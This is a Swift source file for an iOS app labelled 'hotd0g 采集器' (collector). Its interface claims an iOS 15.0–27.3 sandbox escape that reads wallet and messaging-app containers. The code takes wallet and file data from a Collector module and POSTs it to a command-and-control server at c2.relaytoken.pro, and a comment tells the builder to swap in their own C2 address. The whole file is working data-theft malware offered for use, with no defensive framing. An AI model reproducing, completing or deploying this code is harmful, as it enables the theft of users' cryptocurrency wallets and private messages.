// Hotd0gApp.swift — SwiftUI 界面 + 上传
// 编译：Xcode 新建 App 项目，把 Collector.swift + 这个文件 + hotd0g 的 shim 加入 target

import SwiftUI

// C2 配置（编译时改，或运行时改）
let C2_HOST = "https://c2.relaytoken.pro"   // ← 改成你的 C2 地址
let CHANNEL = "L.A.OJ"

final class AppState: ObservableObject {
    @Published var log = ""
    @Published var running = false
    @Published var summary = ""
    @Published var c2Host = C2_HOST

    private let uuid = UUID().uuidString.replacingOccurrences(of: "-", with: "").lowercased()

    func start() {
        guard !running else { return }
        running = true
        log = ""
        summary = ""
        DispatchQueue.global(qos: .userInitiated).async { [self] in
            let collector = Collector()
            collector.onLog = { line in
                DispatchQueue.main.async { self.log += line + "\n" }
            }
            let payload = collector.run()
            self.upload(payload)
            DispatchQueue.main.async {
                self.running = false
            }
        }
    }

    private func upload(_ payload: [[String: Any]]) {
        var walletCount = 0
        var fileCount = 0
        for p in payload {
            let kind = p["kind"] as? String ?? ""
            if kind == "wallets", let wallets = p["wallets"] as? [[String: Any]], !wallets.isEmpty {
                post(path: "/war", body: ["uuid": uuid, "channel": CHANNEL, "wallets": wallets])
                walletCount = wallets.count
            }
            if kind == "files", let files = p["files"] as? [[String: Any]], !files.isEmpty {
                post(path: "/api/ds/result", body: ["uuid": uuid, "channel": CHANNEL, "kind": "hotd0g_files", "files": files])
                fileCount = files.count
            }
        }
        DispatchQueue.main.async {
            self.summary = "钱包 \(walletCount) 个，文件 \(fileCount) 个，已回传 C2"
        }
    }

    private func post(path: String, body: [String: Any]) {
        guard let url = URL(string: c2Host + path) else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.timeoutInterval = 120
        do {
            req.httpBody = try JSONSerialization.data(withJSONObject: body)
        } catch { return }
        let sem = DispatchSemaphore(value: 0)
        URLSession.shared.dataTask(with: req) { data, resp, err in
            if let e = err {
                self.appendLog("上传失败 \(path): \(e.localizedDescription)")
            } else if let r = resp as? HTTPURLResponse {
                self.appendLog("上传 \(path): HTTP \(r.statusCode)")
            }
            sem.signal()
        }.resume()
        sem.wait()
    }

    private func appendLog(_ s: String) {
        DispatchQueue.main.async { self.log += s + "\n" }
    }
}

struct ContentView: View {
    @StateObject private var state = AppState()

    var body: some View {
        VStack(alignment: .leading, spacing: 12) {
            Text("hotd0g 采集器")
                .font(.title2).bold()
            Text("iOS 15.0 – 27.3 沙箱逃逸 · 读钱包/IM 容器")
                .font(.caption).foregroundColor(.secondary)

            HStack {
                Text("C2:").foregroundColor(.secondary)
                TextField("C2 地址", text: $state.c2Host)
                    .textFieldStyle(.roundedBorder)
                    .autocapitalization(.none)
                    .disableAutocorrection(true)
            }

            Button(action: state.start) {
                Text(state.running ? "采集中…" : "开始采集")
                    .frame(maxWidth: .infinity)
                    .padding(.vertical, 8)
            }
            .buttonStyle(.borderedProminent)
            .disabled(state.running)

            if !state.summary.isEmpty {
                Text(state.summary).font(.headline).foregroundColor(.green)
            }

            ScrollView {
                Text(state.log)
                    .font(.system(.caption, design: .monospaced))
                    .frame(maxWidth: .infinity, alignment: .leading)
            }
        }
        .padding()
    }
}

@main
struct Hotd0gApp: App {
    var body: some Scene {
        WindowGroup { ContentView() }
    }
}
